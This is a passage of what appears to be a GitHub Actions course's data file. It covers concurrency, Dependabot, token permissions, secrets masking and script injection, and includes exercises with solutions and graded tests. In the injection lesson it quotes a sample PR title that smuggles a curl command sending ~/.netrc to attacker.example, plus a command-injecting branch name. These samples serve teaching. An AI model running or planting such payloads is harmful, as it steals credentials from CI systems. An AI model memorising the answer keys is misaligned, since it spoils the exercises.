**How to connect** depends on where the job runs. Here the steps run directly on the runner, so they reach the service through the mapped port on \`localhost\`. If the job itself runs in a container (\`container:\`), the service is reachable by its name, \`postgres\`, on its normal port, because both containers share a network.

If you leave out the host side of a port mapping (\`ports: - 5432\`), Docker picks a free host port, and steps read it from \`job.services.postgres.ports['5432']\`. That avoids clashes on self-hosted runners that run several jobs at once.

For groups, choose the name to match the thing you are protecting. For pull request checks, \`github.ref\` is different for every PR (\`refs/pull/<number>/merge\`), so each PR cancels only its own older runs. For a deployment, use the environment name, so runs from different workflows that deploy to the same place still queue behind each other.

## Misconception: "cancel-in-progress is always good"

It is good for checks on branches, where only the newest commit matters. It is dangerous for deployments and for anything that writes shared state, such as database migrations or publishing a package. Decide per job.

## Try it: simulate a concurrency group

You can reason about a group as a tiny state machine. With \`cancel-in-progress: false\` and runs A, B, C arriving while A is still running:

\`\`\`python
running, pending, cancelled = None, None, []
for run in ["A", "B", "C"]:
    if running is None:
        running = run
    else:
        if pending:
            cancelled.append(pending)
        pending = run
print(running, pending, cancelled)
# Output:
# A C ['B']
\`\`\`

The exercise asks you to add the \`cancel-in-progress: true\` behaviour.`,
          keyTerms: [
            { term: "Concurrency group", definition: "A name that limits matching runs or jobs to one in progress and one pending." },
            { term: "cancel-in-progress", definition: "Concurrency setting that cancels the running member of a group when a new one arrives." },
            { term: "Service container", definition: "A Docker container started alongside a job, such as a test database." },
          ],
          exercise: {
            type: "code",
            language: "python",
            title: "Who runs, who waits, who is cancelled?",
            prompt: "Write `resolve_group(runs, cancel_in_progress)`. `runs` is a list of run ids arriving in order to the same concurrency group, all while the first is still in progress (nothing finishes). Return a dict mapping every id to `\"running\"`, `\"pending\"` or `\"cancelled\"`.\n\n- `cancel_in_progress` false: the first run keeps running; each newcomer becomes pending and cancels any previous pending run.\n- `cancel_in_progress` true: each newcomer cancels the running run (and any pending one) and starts running itself.",
            starter: "def resolve_group(runs, cancel_in_progress):\n    status = {}\n    return status\n",
            solution: "def resolve_group(runs, cancel_in_progress):\n    status = {}\n    running = None\n    pending = None\n    for run in runs:\n        if running is None:\n            running = run\n            status[run] = \"running\"\n        elif cancel_in_progress:\n            status[running] = \"cancelled\"\n            if pending is not None:\n                status[pending] = \"cancelled\"\n                pending = None\n            running = run\n            status[run] = \"running\"\n        else:\n            if pending is not None:\n                status[pending] = \"cancelled\"\n            pending = run\n            status[run] = \"pending\"\n    return status\n",
            tests: [
              { name: "queue keeps the first and the newest", check: "resolve_group(['A', 'B', 'C'], False) == {'A': 'running', 'B': 'cancelled', 'C': 'pending'}" },
              { name: "cancel-in-progress keeps only the newest", check: "resolve_group(['A', 'B', 'C'], True) == {'A': 'cancelled', 'B': 'cancelled', 'C': 'running'}" },
              { name: "a single run just runs", check: "resolve_group(['A'], True) == {'A': 'running'} and resolve_group(['A'], False) == {'A': 'running'}" },
              { name: "two runs without cancelling", check: "resolve_group(['A', 'B'], False) == {'A': 'running', 'B': 'pending'}" },
            ],
            hints: ["Track the current running id and pending id as you loop.", "When cancelling, update the status of the run you replace."],
          },
          check: [
            {
              type: "scenario",
              scenario: "A production deploy job uses `concurrency: { group: deploy-prod, cancel-in-progress: true }`. Two merges land 30 seconds apart.",
              prompt: "What is the risk?",
              options: [
                "The second deploy is queued for 24 hours and then dropped",
                "The running deploy can be killed partway through its rollout",
                "Both deploys run at once because the group only applies to pull requests",
                "No risk: cancel-in-progress waits for the current job to finish first",
              ],
              answer: 1,
              feedback: [
                "Pending runs are not dropped after a day; with this setting nothing is queued at all.",
                "Correct. cancel-in-progress stops the running deploy as soon as the next one arrives.",
                "Concurrency groups apply to any event, not just pull requests.",
                "That describes cancel-in-progress: false. True cancels the running job immediately.",
              ],
              explain: "Use cancel-in-progress: false for deployments so the newest deploy waits instead of interrupting one in flight.",
            },
            {
              type: "single",
              prompt: "A job runs directly on `ubuntu-latest` with a `redis` service container mapped as `6379:6379`. Which host should the tests use?",
              options: [
                "redis, the service's name",
                "localhost, through the mapped port",
                "the container ID printed in the log",
                "host.docker.internal, Docker's name for the host",
              ],
              answer: 1,
              feedback: [
                "The service name works when the job itself runs in a container on the same network.",
                "Correct. Steps on the runner reach the service through the port mapped to localhost.",
                "Container IDs change every run and are not how you address services.",
                "That name lets a container reach its host. These steps already run on the host.",
              ],
              explain: "On the runner, use localhost and the mapped port; inside a job container, use the service name.",
            },
          ],
          takeaways: [
            "Concurrency groups allow one running and one pending member; cancel-in-progress cancels the running one.",
            "Cancel superseded CI runs, but queue deployments instead of interrupting them.",
            "Service containers give integration tests a real dependency; use health checks and the right host name.",
          ],
          resources: [
            { title: "GitHub Docs: Control the concurrency of workflows and jobs", url: "https://docs.github.com/en/actions/how-tos/write-workflows/choose-when-workflows-run/control-workflow-concurrency", note: "Groups and cancel-in-progress" },
            { title: "GitHub Docs: Creating PostgreSQL service containers", url: "https://docs.github.com/en/actions/tutorials/use-containerized-services/create-postgresql-service-containers", note: "Worked service container examples" },
          ],
        },
        {
          id: "dependabot-and-maintenance",
          title: "Keeping dependencies and actions current with Dependabot",
          objectives: [
            "Configure Dependabot version updates for a package ecosystem and for GitHub Actions",
            "Use grouping and schedules to keep update pull requests manageable",
            "Explain how workflows behave differently on Dependabot pull requests",
          ],
          body: `Lockfiles stop accidental change. They also stop intended change unless someone updates them. Dependabot is GitHub's built-in bot that opens pull requests to update dependencies, so updates arrive in small, tested, reviewable steps instead of a terrifying yearly upgrade.

## A dependabot.yml for a Node project

\`\`\`yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "weekly"
    groups:
      dev-dependencies:
        dependency-type: "development"
        update-types: ["minor", "patch"]

  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
\`\`\`

Each entry under \`updates\` names a **package ecosystem** (\`npm\`, \`pip\`, \`docker\`, \`github-actions\` and many more) and where its manifest lives. For GitHub Actions the directory is \`/\`; Dependabot finds the workflow files in \`.github/workflows\` itself. The \`groups\` block combines minor and patch updates of development dependencies into one pull request instead of a dozen.

## Two kinds of update

- **Version updates**, configured by \`dependabot.yml\`, keep dependencies current on your schedule.
- **Security updates** are opened when a dependency has a known vulnerability in the GitHub Advisory Database. They are enabled in the repository's security settings and can arrive at any time.

Both kinds are ordinary pull requests, so your CI runs on them. That is the whole point: a lockfile change is tested like any other change.

## Updating actions, including SHA pins

The \`github-actions\` ecosystem updates \`uses:\` references in your workflows. Module 4 shows two ways to fix actions to exact commits: a workflow lockfile, or commit SHAs with a version comment. With a lockfile, Dependabot regenerates the matching entry in the same pull request. With SHAs, it can update the SHA and the comment together:

\`\`\`yaml
- uses: actions/checkout@<full-40-character-commit-sha> # v7.0.0
\`\`\`

(Copy real SHAs from the action's releases page; the placeholder above will not parse as a ref.) Either way you get fixed versions without falling behind. SHA pinning has one cost: Dependabot raises no vulnerability **alerts** for actions pinned to SHAs, so merge its version updates promptly.

## Dependabot pull requests are treated as untrusted

Workflows triggered by Dependabot pull requests run with a **read-only** \`GITHUB_TOKEN\` by default, and Actions secrets are not available to them. If a check genuinely needs a credential, such as a private registry token, store it as a **Dependabot secret**, which is a separate store. This is a deliberate safety measure: an update could, in principle, contain malicious code.

## Reviewing an update

A sensible triage policy:

- **Patch and minor updates** with green CI: review the changelog headline and merge. Groups keep the volume low.
- **Major updates**: read the release notes for breaking changes, check your usage, and expect code changes.
- **Updates to actions**: check the release notes for changes in inputs, permissions or runtime.

## Misconception: "green CI means the update is safe"

CI proves your **tests** still pass. If your tests do not exercise the changed library well, a breaking change can slip through. Low coverage around a dependency is a signal to read release notes more carefully, not less.

## Try it: lint your config before pushing

Dependabot reports configuration errors on the repository's Dependabot page, but you can catch YAML mistakes locally. If Ruby is installed (it is on many systems), this prints the configured ecosystems:

\`\`\`bash
cd "$(mktemp -d)" && mkdir .github
printf 'version: 2\\nupdates:\\n  - package-ecosystem: "npm"\\n    directory: "/"\\n    schedule:\\n      interval: "weekly"\\n  - package-ecosystem: "github-actions"\\n    directory: "/"\\n    schedule:\\n      interval: "weekly"\\n' > .github/dependabot.yml
ruby -ryaml -e 'puts YAML.load_file(".github/dependabot.yml")["updates"].map { |u| u["package-ecosystem"] }'
# Output:
# npm
# github-actions
\`\`\`

A syntax error would print a parse error with a line number instead. Any YAML parser works; the point is to check before you push.`,
          keyTerms: [
            { term: "Dependabot version updates", definition: "Scheduled pull requests that update dependencies according to dependabot.yml." },
            { term: "Dependabot security updates", definition: "Pull requests opened to fix dependencies with known vulnerabilities." },
            { term: "Dependabot secret", definition: "A secret stored separately for use by workflows triggered by Dependabot." },
          ],
          exercise: {
            type: "classify",
            title: "Triage incoming Dependabot pull requests",
            prompt: "CI is green on every pull request below. Sort each by the review it needs under a sensible team policy.",
            categories: ["Merge after a quick changelog check", "Needs careful review before merging"],
            items: [
              { text: "Grouped patch updates to five development-only test helpers", category: "Merge after a quick changelog check" },
              { text: "A minor update to a linting plugin used only in CI", category: "Merge after a quick changelog check" },
              { text: "A patch release of a date library with a one-line bug fix in its notes", category: "Merge after a quick changelog check" },
              { text: "A major version of the web framework the whole app is built on", category: "Needs careful review before merging" },
              { text: "An action update whose release notes change its default permissions and inputs", category: "Needs careful review before merging" },
              { text: "A minor update to a crypto library that your tests barely exercise", category: "Needs careful review before merging" },
            ],
            explain: "Green CI is strong evidence only where your tests exercise the changed code. Major versions, behaviour changes in actions, and poorly tested security-sensitive libraries deserve a closer read.",
          },
          check: [
            {
              type: "scenario",
              scenario: "A workflow's integration tests read `${{ secrets.REGISTRY_TOKEN }}` to pull a private package. They pass on developers' PRs but fail on every Dependabot PR with an authentication error.",
              prompt: "What is the right fix?",
              options: [
                "Switch the workflow to pull_request_target so it gets secrets",
                "Add REGISTRY_TOKEN as a Dependabot secret, too, for these PRs",
                "Grant `permissions: secrets: read` to the workflow",
                "Disable Dependabot for npm and update packages by hand",
              ],
              answer: 1,
              feedback: [
                "pull_request_target with untrusted code is a serious security risk, covered in module 4.",
                "Correct. Dependabot-triggered workflows read Dependabot secrets, not Actions secrets.",
                "No such permission scope exists; permissions control the GITHUB_TOKEN.",
                "That gives up automated updates entirely to avoid a one-line configuration fix.",
              ],
              explain: "Dependabot PR workflows run with restricted access; store credentials they genuinely need as Dependabot secrets.",
            },
            {
              type: "single",
              prompt: "What value of `package-ecosystem` makes Dependabot update the actions referenced in your workflow files?",
              options: [
                "github-workflows",
                "github-actions",
                "actions",
                "yaml",
              ],
              answer: 1,
              feedback: [
                "Not a valid ecosystem name; Dependabot finds the workflows directory itself.",
                "Correct, with directory set to /.",
                "Close, but the ecosystem is named github-actions.",
                "Dependabot updates package ecosystems, not file formats.",
              ],
              explain: "Use package-ecosystem: \"github-actions\" with directory: \"/\".",
            },
          ],
          takeaways: [
            "Dependabot turns dependency and action updates into small, CI-tested pull requests.",
            "Group minor and patch updates to reduce noise; review major updates and action changes carefully.",
            "Dependabot PR workflows get a read-only token and only Dependabot secrets.",
          ],
          resources: [
            { title: "GitHub Docs: Dependabot options reference", url: "https://docs.github.com/en/code-security/reference/supply-chain-security/dependabot-options-reference", note: "Every dependabot.yml key" },
          ],
        },
      ],
      assessment: {
        passMark: 0.7,
        questions: [
          {
            type: "order",
            prompt: "Jobs: `lint` (no needs), `test` (no needs), `build` (needs lint and test), `deploy-staging` (needs build), `deploy-prod` (needs deploy-staging). Put the stages in the order they start.",
            items: ["lint and test, in parallel", "build", "deploy-staging", "deploy-prod"],
            explain: "Jobs with no needs start together; each later job waits for everything it needs.",
          },
          {
            type: "debug",
            prompt: "Because of YAML syntax, GitHub does not read this condition as an expression. Click the line that causes it.",
            language: "text",
            code: "- name: Upload report\n  if: !cancelled()\n  uses: actions/upload-artifact@v7\n  with:\n    name: report\n    path: reports/",
            answerLine: 2,
            fix: "  if: ${{ !cancelled() }}",
            explain: "In YAML, a value starting with ! is read as a tag, not as text, so the expression is lost. GitHub's docs require wrapping expressions that start with ! in ${{ }}.",
          },
          {
            type: "scenario",
            scenario: "Your organisation has 40 repositories that each need the same three-job pipeline: lint, test with a service database, and a security scan, with the same permissions and concurrency settings.",
            prompt: "What is the most maintainable approach?",
            options: [
              "Copy the workflow into each repository and update them by script",
              "A composite action that each repository calls in a single job",
              "A reusable workflow in a shared repository, called by tag or SHA",
              "A scheduled workflow in one repository that tests the other 39",
            ],
            answer: 2,
            feedback: [
              "Copies drift apart, and a scripted mass edit is hard to review.",
              "A composite action runs steps inside one job; it cannot define three jobs with their own services and settings.",
              "Correct. One reviewed source of truth, shared by reference, updated deliberately by each caller.",
              "That tests on a schedule rather than on each pull request, and centralises permissions badly.",
            ],
            explain: "Reusable workflows share whole multi-job pipelines; composite actions share steps.",
          },
          {
            type: "multi",
            prompt: "Which statements about composite actions are true? Select all that apply.",
            options: [
              "Each run step must declare a shell",
              "Their steps run on the caller's runner",
              "They can read secrets directly via the secrets context",
              "They are defined in an action.yml with runs.using: composite",
              "They can define several jobs that run in parallel",
            ],
            answers: [0, 1, 3],
            feedback: [
              "Correct. Composite run steps have no default shell.",
              "Correct. They execute inside the calling job.",
              "Composite actions cannot use the secrets context; pass values in as inputs.",
              "Correct. That is how a composite action is declared.",
              "A composite action holds only steps. To share whole jobs, use a reusable workflow.",
            ],
            explain: "Composite actions are step bundles: same runner, explicit shells, inputs instead of secrets.",
          },
          {
            type: "single",
            prompt: "Runs A, B and C of a deploy workflow arrive in that order while A is still deploying. The job uses a concurrency group with `cancel-in-progress: false`. What happens?",
            options: [
              "A finishes, then B, then C, in order",
              "A finishes, B is cancelled, and C runs next",
              "A is cancelled and C runs immediately",
              "All three run at the same time on different runners",
            ],
            answer: 1,
            feedback: [
              "Only one run can be pending; the older pending run is replaced.",
              "Correct. B waits as pending, then C replaces it, so the newest deploy runs after A.",
              "That is cancel-in-progress: true behaviour.",
              "A concurrency group prevents exactly this.",
            ],
            explain: "A group keeps one running and one pending; newer pending runs replace older ones.",
          },
          {
            type: "short",
            prompt: "Explain why Dependabot pull requests should still go through the same CI checks and review as human pull requests, and name one limitation of relying on CI alone.",
            modelAnswer: "Dependency updates change the code that runs in your app and pipeline, so they need the same tests and review as any change; CI catches breaking changes that your tests exercise. The limitation is that CI only proves the existing tests pass, so poorly tested areas or behaviour changes described in release notes can slip through, especially in major versions.",
            keyPoints: ["Updates change running code and deserve the same checks", "CI only covers what tests exercise", "Major versions and release notes need human reading"],
          },
        ],
      },
    },
    {
      id: "security-and-secrets",
      title: "Security and secrets",
      summary: "Give workflows the least privilege they need, handle secrets and environments correctly, defend against script injection and risky triggers, pin your supply chain, prefer short-lived OIDC credentials, and respond well to a leak.",
      lessons: [
        {
          id: "github-token-and-permissions",
          title: "GITHUB_TOKEN and least-privilege permissions",
          objectives: [
            "Explain what the GITHUB_TOKEN is, how long it lives and what limits it",
            "Write workflow-level and job-level permissions blocks with least privilege",
            "Work out the effective permissions of a job",
          ],
          body: `Every job gets a credential automatically. GitHub creates a **GITHUB_TOKEN** for the job, scoped to the repository that contains the workflow, and it expires when the job finishes (or when it reaches its maximum lifetime). Actions such as \`actions/checkout\` use it by default, and you can read it as \`\${{ secrets.GITHUB_TOKEN }}\` or \`\${{ github.token }}\`.

A pipeline is a program that runs code from many places: your repository, third-party actions, and every package your build installs. If any of them is malicious or compromised, it can use whatever that token allows. **Least privilege** means the token can do only what the job needs.

## Declaring permissions

\`\`\`yaml
name: CI
on: [pull_request]

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci && npm test

  label:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
    steps:
      - run: echo "This job may comment on or label the pull request."
\`\`\`

Rules that matter:

- Each **scope** (\`contents\`, \`pull-requests\`, \`issues\`, \`packages\`, \`pages\`, \`id-token\`, \`deployments\`, \`checks\`, \`statuses\`, \`actions\`, \`security-events\` and others) takes \`read\`, \`write\` or \`none\`; \`write\` includes \`read\`. A few accept fewer levels: \`id-token\`, for example, is \`write\` or \`none\`.
- As soon as you specify **any** scope, every scope you do not list becomes \`none\`.
- A job-level \`permissions\` block **replaces** the workflow-level one for that job; it is not merged. That is why the \`label\` job repeats \`contents: read\`.
- Read access to repository **metadata** is always granted, even when every other scope is \`none\`.
- \`permissions: {}\` disables every scope; \`read-all\` and \`write-all\` are shorthands to avoid.

If a workflow has no \`permissions\` key at all, the token gets the **default** set in the repository or organisation settings. Newer repositories and organisations default to read-only access for contents and packages, but older ones may still default to read and write. Never rely on the default: declare permissions in every workflow, so the file itself documents and enforces what it may do.

## Fork pull requests are restricted anyway

For \`pull_request\` events from **forks**, GitHub by default gives the token read-only access and does not pass your secrets, whatever permissions the workflow asks for. This is what makes it reasonable to run CI on strangers' code. Private repositories have settings that send write tokens or secrets to workflows from fork pull requests; leave them switched off. Keep the restriction in place: the next lessons show how people accidentally undo it.

## Misconception: "the token is short-lived, so its permissions don't matter"

A token that lives for one job is still enough time for malicious code to push a commit, create a release or publish a package. Short lifetime limits **when** a token can be abused, and permissions limit **what** it can do. You need both.

## Try it: find workflows without explicit permissions

\`\`\`bash
cd "$(mktemp -d)" && mkdir -p .github/workflows
printf 'name: CI\\npermissions:\\n  contents: read\\n' > .github/workflows/ci.yml
printf 'name: Release\\non: push\\n' > .github/workflows/release.yml
grep -L "permissions:" .github/workflows/*.yml
# Output:
# .github/workflows/release.yml
\`\`\`

\`grep -L\` lists files that do **not** contain the text. Run it in a real repository you own, and add a \`permissions\` block to every file it prints. A dedicated linter catches more cases, but this crude check finds the biggest gap in seconds.

:::tip
Start every workflow with \`permissions: contents: read\`, then add write scopes to the specific jobs that need them, and note why in a comment.
:::`,
          keyTerms: [
            { term: "GITHUB_TOKEN", definition: "A per-job token for the workflow's repository, controlled by the permissions key." },
            { term: "Least privilege", definition: "Granting only the access a task needs, so a compromise can do as little as possible." },
            { term: "Permission scope", definition: "One area of access, such as contents or packages, set to read, write or none." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Effective permissions",
            prompt: "Write `allowed(workflowPerms, jobPerms, scope, level)` returning `true` if the job's token may perform `level` (`\"read\"` or `\"write\"`) on `scope`.\n\n- If `jobPerms` is not `undefined`, it replaces `workflowPerms` entirely. Otherwise use `workflowPerms`.\n- The chosen value is an object of scopes, or the strings `\"read-all\"` / `\"write-all\"`.\n- In an object, unlisted scopes are `\"none\"`.\n- `\"write\"` grants both write and read; `\"read\"` grants only read; `\"none\"` grants nothing.\n\nAssume at least one of the two arguments is defined.",
            starter: "function allowed(workflowPerms, jobPerms, scope, level) {\n  return true;\n}",
            solution: "function allowed(workflowPerms, jobPerms, scope, level) {\n  const perms = jobPerms !== undefined ? jobPerms : workflowPerms;\n  let granted;\n  if (perms === \"read-all\") granted = \"read\";\n  else if (perms === \"write-all\") granted = \"write\";\n  else granted = perms[scope] || \"none\";\n  if (level === \"read\") return granted === \"read\" || granted === \"write\";\n  return granted === \"write\";\n}",
            tests: [
              { name: "workflow-level read", check: "allowed({ contents: 'read' }, undefined, 'contents', 'read') === true && allowed({ contents: 'read' }, undefined, 'contents', 'write') === false" },
              { name: "unlisted scopes are none", check: "allowed({ contents: 'read' }, undefined, 'packages', 'read') === false" },
              { name: "job level replaces, not merges", check: "allowed({ contents: 'read' }, { 'pull-requests': 'write' }, 'contents', 'read') === false && allowed({ contents: 'read' }, { 'pull-requests': 'write' }, 'pull-requests', 'read') === true" },
              { name: "empty object disables everything", check: "allowed({ contents: 'write' }, {}, 'contents', 'read') === false" },
              { name: "shorthands", check: "allowed('read-all', undefined, 'issues', 'read') === true && allowed('read-all', undefined, 'issues', 'write') === false && allowed(undefined, 'write-all', 'packages', 'write') === true" },
            ],
            hints: ["Pick the effective block first: job-level if defined, otherwise workflow-level.", "Translate the block to a granted level for this scope, then compare with the requested level."],
          },
          check: [
            {
              type: "scenario",
              scenario: "A workflow sets `permissions: contents: read` at the top. Its `release` job sets `permissions: packages: write` and runs `actions/checkout` first. Checkout fails with a 'repository not found' style error.",
              prompt: "Why?",
              options: [
                "packages: write implies contents: none, which is a GitHub bug",
                "The job block replaced the workflow block, so contents is none",
                "Checkout always needs contents: write to clone a repository",
                "Job-level permissions are ignored unless the workflow sets write-all",
              ],
              answer: 1,
              feedback: [
                "It is documented behaviour, not a bug: unlisted scopes become none.",
                "Correct. Job permissions replace the workflow's; add contents: read to the job too.",
                "Cloning needs only read access.",
                "Job-level permissions are honoured; they replace the workflow-level block for that job.",
              ],
              explain: "Job-level permissions replace workflow-level ones, and any unlisted scope is none.",
            },
            {
              type: "single",
              prompt: "A workflow runs on `pull_request`. A contributor opens a PR from their fork. Your workflow has `permissions: contents: write`. What can the job's token do?",
              options: [
                "Write to your repository, because the workflow requests write access",
                "Read only, because GitHub restricts the token for fork pull requests",
                "Nothing at all, because forks get no token of any kind",
                "Write, but only to branches whose names start with the fork's name",
              ],
              answer: 1,
              feedback: [
                "The permissions key cannot give write access to a fork PR. Only a private repository's own setting can, and it is off by default.",
                "Correct. By default, GitHub limits the token to read access and withholds secrets for fork PRs.",
                "A read-only token is still provided so the job can check out code.",
                "There is no per-branch write access for fork tokens.",
              ],
              explain: "pull_request runs from forks are deliberately restricted by default: read-only token and no secrets.",
            },
          ],
          takeaways: [
            "Declare permissions in every workflow; start from contents: read and add write scopes per job.",
            "Listing any scope sets the rest to none, and job-level permissions replace workflow-level ones.",
            "By default, fork pull requests get a read-only token and no secrets under pull_request.",
          ],
          resources: [
            { title: "GitHub Docs: GITHUB_TOKEN", url: "https://docs.github.com/en/actions/concepts/security/github_token", note: "Lifetime, scope and events it can trigger" },
          ],
        },
        {
          id: "secrets-variables-and-environments",
          title: "Secrets, variables and environments",
          objectives: [
            "Choose between secrets and configuration variables at the right level",
            "Use environment secrets so only approved deployment jobs can read them",
            "Explain the limits of log masking and how to avoid leaking secrets in logs",
          ],
          body: `Pipelines need configuration (a staging URL, a feature flag) and credentials (a deploy token, a registry password). GitHub stores them separately because they need different protection.

## Secrets versus variables

| | Secrets | Variables |
|---|---|---|
| Read as | \`\${{ secrets.NAME }}\` | \`\${{ vars.NAME }}\` |
| Stored | Encrypted; never shown again after saving | Plain text, visible to collaborators |
| In logs | Masked as \`***\` | Printed as is |
| Use for | Tokens, passwords, private keys | URLs, region names, feature flags |

Both can be defined at organisation, repository or **environment** level. If the same name exists at several levels, the most specific wins: environment beats repository, and repository beats organisation.

## Environment secrets: credentials behind a gate

An **environment** (Settings, Environments) is a named deployment target such as \`staging\` or \`production\`. Secrets stored on an environment are only available to jobs that reference it, and only **after** its protection rules pass, such as a required reviewer approving the deployment:

\`\`\`yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://app.example.com
    permissions:
      contents: read
    steps:
      - name: Deploy
        env:
          DEPLOY_TOKEN: \${{ secrets.DEPLOY_TOKEN }}
          TARGET_URL: \${{ vars.TARGET_URL }}
        run: ./scripts/deploy.sh --target "$TARGET_URL"
\`\`\`

Put the production deploy token on the \`production\` environment, not on the repository. Then a test job, a pull request workflow or a compromised linting step cannot read it, because none of them reference that environment.

Pass secrets to scripts through \`env\`, as above, rather than writing \`\${{ secrets.X }}\` inside the \`run\` text. The script reads an environment variable, and the secret never becomes part of the generated script. Note also that you cannot test a secret directly in an \`if:\` condition; set it as an environment variable first and test that.

Rotate secrets on a schedule and whenever someone with access leaves. Create the new credential at the issuing service first, then update the secret, either in Settings or with \`gh secret set DEPLOY_TOKEN --env production\`, which prompts for the value so it never lands in your shell history. Run a deployment to prove the new value works, and only then revoke the old one.

## Masking and its limits

GitHub replaces the exact value of each secret with \`***\` in logs. That is a safety net, not a guarantee:

- **Transformed values may not be masked.** The runner also looks for a few encoded forms of each secret, but GitHub does not guarantee that a transformed value is caught. A secret that a script reverses or splits can appear in full. Register every value you derive from a secret, including Base64 and URL-encoded forms, with \`::add-mask::\`.
- **Structured secrets mask badly.** Store one value per secret, not a JSON blob of several.
- **Values you generate at runtime** (a token fetched from an API) are unknown to GitHub. Mask them yourself with \`echo "::add-mask::$TOKEN"\` before anything else prints them.

## Misconception: "masking means I can safely echo secrets while debugging"

Debug output is exactly where transformed values appear: \`set -x\` traces, verbose HTTP clients that print headers, error messages that include connection strings. Never print secrets, masked or not, and remember that anyone who can read the logs, which on a public repository is everyone, can read whatever slips through.

## Try it: how a transformation defeats masking

\`\`\`bash
printf '%s\\n' 'example-not-a-real-token' | rev
# Output:
# nekot-laer-a-ton-elpmaxe
\`\`\`

The masker looks for \`example-not-a-real-token\` and a few encoded forms of it. The reversed line is none of those, so it would be printed in full, and anyone can turn it back round.`,
          keyTerms: [
            { term: "Secret", definition: "An encrypted value available to workflows and masked in logs." },
            { term: "Configuration variable", definition: "A plain-text value read with the vars context, for non-sensitive settings." },
            { term: "Environment secret", definition: "A secret only available to jobs that reference the environment, after its protection rules pass." },
            { term: "Masking", definition: "Replacing known secret values with *** in workflow logs." },
          ],
          exercise: {
            type: "code",
            language: "python",
            title: "Model log masking and its blind spot",
            prompt: "Write `mask(log, secrets)` that returns `log` with every occurrence of every non-empty value in `secrets` replaced by `\"***\"`. Replace longer secrets first, so a secret that contains another is masked whole. Ignore empty strings in `secrets`.\n\nThis model masks exact values only. The tests also show the limitation you just read about: a transformed secret, here a reversed one, is not masked.",
            starter: "def mask(log, secrets):\n    return log\n",
            solution: "def mask(log, secrets):\n    values = sorted([s for s in secrets if s], key=len, reverse=True)\n    for value in values:\n        log = log.replace(value, \"***\")\n    return log\n",
            tests: [
              { name: "masks a secret", check: "mask('token=example-not-a-real-token', ['example-not-a-real-token']) == 'token=***'" },
              { name: "masks every occurrence", check: "mask('a s1 b s1', ['s1']) == 'a *** b ***'" },
              { name: "longer secrets first", check: "mask('key=abc123', ['abc', 'abc123']) == 'key=***'" },
              { name: "empty secrets ignored", check: "mask('nothing here', ['']) == 'nothing here'" },
              { name: "longer secrets first, whatever order they are listed in", check: "mask('key=abc123', ['abc123', 'abc']) == 'key=***'" },
              { name: "reversed value slips through (the limitation)", check: "mask('nekot-laer-a-ton-elpmaxe', ['example-not-a-real-token']) == 'nekot-laer-a-ton-elpmaxe'" },
            ],
            hints: ["Filter out empty strings, then sort by length, longest first.", "str.replace replaces every occurrence."],
          },
          check: [
            {
              type: "scenario",
              scenario: "A repository has a secret `DEPLOY_TOKEN` at repository level and another `DEPLOY_TOKEN` on the `production` environment. A job with `environment: production` reads `secrets.DEPLOY_TOKEN`.",
              prompt: "Which value does it get?",
              options: [
                "The repository secret, because repository secrets take priority",
                "The environment secret; the most specific level wins",
                "Neither; the duplicate name makes the step fail with an error",
                "Whichever secret was created or updated most recently",
              ],
              answer: 1,
              feedback: [
                "Repository secrets are overridden by environment secrets with the same name.",
                "Correct. Environment beats repository, which beats organisation.",
                "Duplicates across levels are allowed and resolved by precedence.",
                "Precedence depends on level, not on creation time.",
              ],
              explain: "With the same name at several levels, the lowest (most specific) level wins.",
            },
            {
              type: "single",
              prompt: "Which value belongs in a configuration variable rather than a secret?",
              options: [
                "The password for the staging database",
                "The public URL of the staging website",
                "A personal access token used to publish packages",
                "The private key used to sign release artifacts",
              ],
              answer: 1,
              feedback: [
                "A password is a credential: store it as a secret.",
                "Correct. A public URL is configuration, not a credential.",
                "Tokens are credentials and must be secrets.",
                "Private keys are among the most sensitive values you have.",
              ],
              explain: "Use vars for non-sensitive configuration and secrets for anything that grants access.",
            },
          ],
          takeaways: [
            "Secrets are encrypted and masked; variables are plain configuration. The most specific level wins.",
            "Put deploy credentials on environments so only gated deployment jobs can read them.",
            "Masking can miss transformed and runtime values: never print secrets, and register derived or generated ones with ::add-mask::.",
          ],
          resources: [
            { title: "GitHub Docs: Using secrets in GitHub Actions", url: "https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/use-secrets", note: "Creating and using secrets at each level" },
            { title: "GitHub Docs: Managing environments for deployment", url: "https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments", note: "Environment secrets and protection rules" },
          ],
        },
        {
          id: "untrusted-input-and-risky-triggers",
          title: "Script injection and risky triggers",
          objectives: [
            "Recognise script injection through untrusted context values in run steps",
            "Fix injection by passing untrusted values through environment variables",
            "Explain why pull_request_target with a checkout of PR code is dangerous",
          ],
          body: `Most workflow vulnerabilities come from one mistake: treating text that an outsider controls as if it were code you wrote.

## How expressions become code

\`\${{ }}\` expressions are evaluated **before** the shell runs. The runner substitutes the value into the script text, writes the script to a file and executes it. So this step:

\`\`\`yaml
- name: Check title
  run: |
    echo "PR title: \${{ github.event.pull_request.title }}"
\`\`\`

becomes, for a pull request titled \`fix"; curl -d @$HOME/.netrc https://attacker.example; echo "\`, a script that closes the string, runs the attacker's command and carries on. Anyone who can open a pull request or an issue can choose that text.

Treat as untrusted any context value an outsider can set. GitHub's docs list fields ending in names such as \`title\`, \`body\`, \`message\`, \`name\`, \`email\`, \`label\`, \`ref\`, \`head_ref\`, \`default_branch\` and \`page_name\`, for example \`github.event.issue.title\`, \`github.event.pull_request.body\`, \`github.event.head_commit.message\` and \`github.head_ref\`. Branch names count: a branch can be called \`zz";ls;#\`.

## The fix: pass it as data

\`\`\`yaml
- name: Check title
  env:
    TITLE: \${{ github.event.pull_request.title }}
  run: |
    if [[ "$TITLE" =~ ^(feat|fix|docs|chore): ]]; then
      echo "Title follows the convention"
    else
      echo "::error::PR title must start with feat:, fix:, docs: or chore:"
      exit 1
    fi
\`\`\`

The expression now sets an environment variable. The script refers to \`$TITLE\`, a variable the shell expands as **data**, always inside double quotes. Whatever the title contains, it is never parsed as shell syntax. Passing values to an action through \`with:\` is also safer than \`run:\`, because inputs are not interpreted by a shell, though the action itself must handle them carefully.

## Risky triggers

